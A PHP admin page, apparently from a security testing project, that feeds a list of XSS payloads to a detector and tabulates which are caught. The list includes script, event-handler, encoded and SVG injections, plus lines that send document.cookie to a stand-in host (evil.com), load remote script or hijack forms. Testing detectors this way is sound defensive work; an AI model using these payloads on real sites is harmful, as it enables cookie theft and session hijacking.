<?php
/**
 * XSS Attack Simulation Tool
 * For testing and demonstrating the XSS detection system
 * 
 * WARNING: This is for testing purposes only!
 * Date: September 5, 2025
 */

include 'config.php';

// Admin only access
validateSession();
if (!isset($_SESSION['username'])) {
    header("Location: index.php?error=access_denied");
    exit;
}

$message = '';
$attack_results = [];

if ($_POST && validateCSRFToken($_POST['csrf_token'] ?? '')) {
    if (isset($_POST['simulate_attacks'])) {
        include 'xss_detector.php';
        $xss_detector = new XSSDetector($koneksi);
        
        // Sample XSS attack payloads for testing
        $test_payloads = [
            // Basic script injections
            '<script>alert("XSS Test")</script>',
            '<script src="http://evil.com/xss.js"></script>',
            'javascript:alert("XSS")',
            
            // Event handlers
            '<img src=x onerror=alert("XSS")>',
            '<div onmouseover=alert("XSS")>Hover me</div>',
            '<body onload=alert("XSS")>',
            
            // Encoded attacks
            '%3Cscript%3Ealert%28%22XSS%22%29%3C%2Fscript%3E',
            '&lt;script&gt;alert("XSS")&lt;/script&gt;',
            '&#60;script&#62;alert("XSS")&#60;/script&#62;',
            
            // CSS injections
            '<style>body{background:url("javascript:alert(\'XSS\')")}</style>',
            '<div style="background:url(javascript:alert(\'XSS\'))">',
            
            // SVG injections
            '<svg onload=alert("XSS")>',
            '<svg><script>alert("XSS")</script></svg>',
            
            // Data URI attacks
            '<iframe src="data:text/html,<script>alert(\'XSS\')</script>">',
            
            // Cookie theft attempts
            '<script>document.location="http://evil.com/steal.php?cookie="+document.cookie</script>',
            
            // Redirect attempts
            '<script>window.location="http://evil.com"</script>',
            
            // Form hijacking
            '<form action="http://evil.com"><input type="submit" value="Click me"></form>',
            
            // Base64 encoded
            base64_encode('<script>alert("XSS")</script>'),
            
            // Mixed case evasion
            '<ScRiPt>alert("XSS")</ScRiPt>',
            
            // Null byte injection
            '<script>alert("XSS")' . chr(0) . '</script>',
            
            // Multiple encoding
            urlencode('<script>alert("XSS")</script>'),
            
            // Legitimate content (should not trigger)
            'This is normal text',
            'user@example.com',
            'Contact us at info@company.com',
        ];
        
        foreach ($test_payloads as $index => $payload) {
            $result = $xss_detector->scanInput($payload, 'TEST', "payload_$index");
            $attack_results[] = [
                'payload' => $payload,
                'detected' => $result !== false,
                'risk_level' => $result ? $result['risk_level'] : 'NONE',
                'attack_type' => $result ? $result['attack_type'] : 'N/A'
            ];
        }
        
        $message = 'Simulated ' . count($test_payloads) . ' attack attempts. Check the XSS Monitor for results.';
    }
}

$csrf_token = generateCSRFToken();
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>XSS Attack Simulator - VulnTest Security</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
    <link href="https://cdn.jsdelivr.net/npm/bootstrap-icons@1.10.5/font/bootstrap-icons.css" rel="stylesheet">
    <style>
        .payload-success { background-color: #d1ecf1; border-color: #b8daff; }
        .payload-danger { background-color: #f8d7da; border-color: #f5c6cb; }
        .payload-warning { background-color: #fff3cd; border-color: #ffeaa7; }
        .payload-info { background-color: #d4edda; border-color: #c3e6cb; }
    </style>
</head>
<body>
    <?php include 'sidebar.php'; ?>
    
    <div class="content p-4">
        <div class="container-fluid">
            <div class="row mb-4">
                <div class="col">
                    <h2><i class="bi bi-bug"></i> XSS Attack Simulator</h2>
                    <p class="text-muted">Test the XSS detection system with various attack payloads</p>
                </div>
            </div>

            <?php if ($message): ?>
                <div class="alert alert-success alert-dismissible fade show">
                    <i class="bi bi-check-circle"></i> <?php echo htmlspecialchars($message); ?>
                    <button type="button" class="btn-close" data-bs-dismiss="alert"></button>
                </div>
            <?php endif; ?>

            <div class="row">
                <div class="col-md-6">
                    <div class="card">
                        <div class="card-header">
                            <h5><i class="bi bi-play-circle"></i> Simulation Controls</h5>
                        </div>
                        <div class="card-body">
                            <div class="alert alert-warning">
                                <i class="bi bi-exclamation-triangle"></i>
                                <strong>Warning:</strong> This tool simulates actual XSS attacks for testing purposes. 
                                Use only in controlled environments!
                            </div>
                            
                            <form method="POST">
                                <input type="hidden" name="csrf_token" value="<?php echo htmlspecialchars($csrf_token); ?>">
                                
                                <div class="mb-3">
                                    <label class="form-label">Simulation Type:</label>
                                    <div class="form-check">
                                        <input class="form-check-input" type="radio" name="simulation_type" value="comprehensive" checked>
                                        <label class="form-check-label">
                                            <strong>Comprehensive Test</strong><br>
                                            <small class="text-muted">Tests 25+ different XSS attack vectors</small>
                                        </label>
                                    </div>
                                </div>
                                
                                <div class="mb-3">
                                    <div class="alert alert-info">
                                        <h6>What will be tested:</h6>
                                        <ul class="mb-0">
                                            <li>Script tag injections</li>
                                            <li>Event handler attacks</li>
                                            <li>Encoded payload attempts</li>
                                            <li>CSS expression injections</li>
                                            <li>SVG-based attacks</li>
                                            <li>Data URI exploits</li>
                                            <li>Cookie theft attempts</li>
                                            <li>Form hijacking</li>
                                            <li>Base64 encoded payloads</li>
                                            <li>Evasion techniques</li>
                                        </ul>
                                    </div>
                                </div>
                                
                                <button type="submit" name="simulate_attacks" class="btn btn-danger">
                                    <i class="bi bi-play-fill"></i> Run XSS Attack Simulation
                                </button>
                            </form>
                        </div>
                    </div>
                </div>
                
                <div class="col-md-6">
                    <div class="card">
                        <div class="card-header">
                            <h5><i class="bi bi-info-circle"></i> Detection Info</h5>
                        </div>
                        <div class="card-body">
                            <h6>Detection Capabilities:</h6>
                            <ul>
                                <li><span class="badge bg-danger">CRITICAL</span> - High-confidence XSS attacks</li>
                                <li><span class="badge bg-warning">HIGH</span> - Likely malicious payloads</li>
                                <li><span class="badge bg-info">MEDIUM</span> - Suspicious patterns</li>
                                <li><span class="badge bg-secondary">LOW</span> - Potentially risky content</li>
                            </ul>
                            
                            <hr>
                            
                            <h6>Automatic Actions:</h6>
                            <ul>
                                <li><strong>Logging:</strong> All attacks are logged with full details</li>
                                <li><strong>Blocking:</strong> Critical attacks trigger IP blocking</li>
                                <li><strong>Monitoring:</strong> Real-time detection and alerting</li>
                                <li><strong>Analysis:</strong> Pattern matching and risk assessment</li>
                            </ul>
                            
                            <hr>
                            
                            <div class="text-center">
                                <a href="xss_attack_logs.php" class="btn btn-primary">
                                    <i class="bi bi-shield-exclamation"></i> View XSS Logs
                                </a>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
            
            <?php if (!empty($attack_results)): ?>
                <div class="row mt-4">
                    <div class="col-12">
                        <div class="card">
                            <div class="card-header">
                                <h5><i class="bi bi-clipboard-data"></i> Simulation Results</h5>
                            </div>
                            <div class="card-body">
                                <div class="table-responsive">
                                    <table class="table table-sm">
                                        <thead>
                                            <tr>
                                                <th>#</th>
                                                <th>Payload</th>
                                                <th>Detected</th>
                                                <th>Risk Level</th>
                                                <th>Attack Type</th>
                                            </tr>
                                        </thead>
                                        <tbody>
                                            <?php foreach ($attack_results as $index => $result): ?>
                                                <tr class="<?php 
                                                    if ($result['risk_level'] === 'CRITICAL') echo 'table-danger';
                                                    elseif ($result['risk_level'] === 'HIGH') echo 'table-warning';
                                                    elseif ($result['risk_level'] === 'MEDIUM') echo 'table-info';
                                                    elseif ($result['risk_level'] === 'LOW') echo 'table-secondary';
                                                    else echo 'table-success';
                                                ?>">
                                                    <td><?php echo $index + 1; ?></td>
                                                    <td>
                                                        <code style="font-size: 0.85em;"><?php echo htmlspecialchars(substr($result['payload'], 0, 80)); ?><?php echo strlen($result['payload']) > 80 ? '...' : ''; ?></code>
                                                    </td>
                                                    <td>
                                                        <?php if ($result['detected']): ?>
                                                            <span class="badge bg-danger">YES</span>
                                                        <?php else: ?>
                                                            <span class="badge bg-success">NO</span>
                                                        <?php endif; ?>
                                                    </td>
                                                    <td>
                                                        <span class="badge bg-<?php 
                                                            echo match($result['risk_level']) {
                                                                'CRITICAL' => 'danger',
                                                                'HIGH' => 'warning',
                                                                'MEDIUM' => 'info',
                                                                'LOW' => 'secondary',
                                                                default => 'success'
                                                            };
                                                        ?>"><?php echo htmlspecialchars($result['risk_level']); ?></span>
                                                    </td>
                                                    <td>
                                                        <small><?php echo htmlspecialchars($result['attack_type']); ?></small>
                                                    </td>
                                                </tr>
                                            <?php endforeach; ?>
                                        </tbody>
                                    </table>
                                </div>
                                
                                <div class="mt-3">
                                    <?php 
                                    $detected_count = count(array_filter($attack_results, function($r) { return $r['detected']; }));
                                    $total_count = count($attack_results);
                                    $detection_rate = $total_count > 0 ? round(($detected_count / $total_count) * 100, 1) : 0;
                                    ?>
                                    <div class="alert alert-info">
                                        <strong>Detection Summary:</strong> 
                                        <?php echo $detected_count; ?> out of <?php echo $total_count; ?> payloads detected 
                                        (<?php echo $detection_rate; ?>% detection rate)
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            <?php endif; ?>
        </div>
    </div>

    <script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/js/bootstrap.bundle.min.js"></script>
</body>
</html>
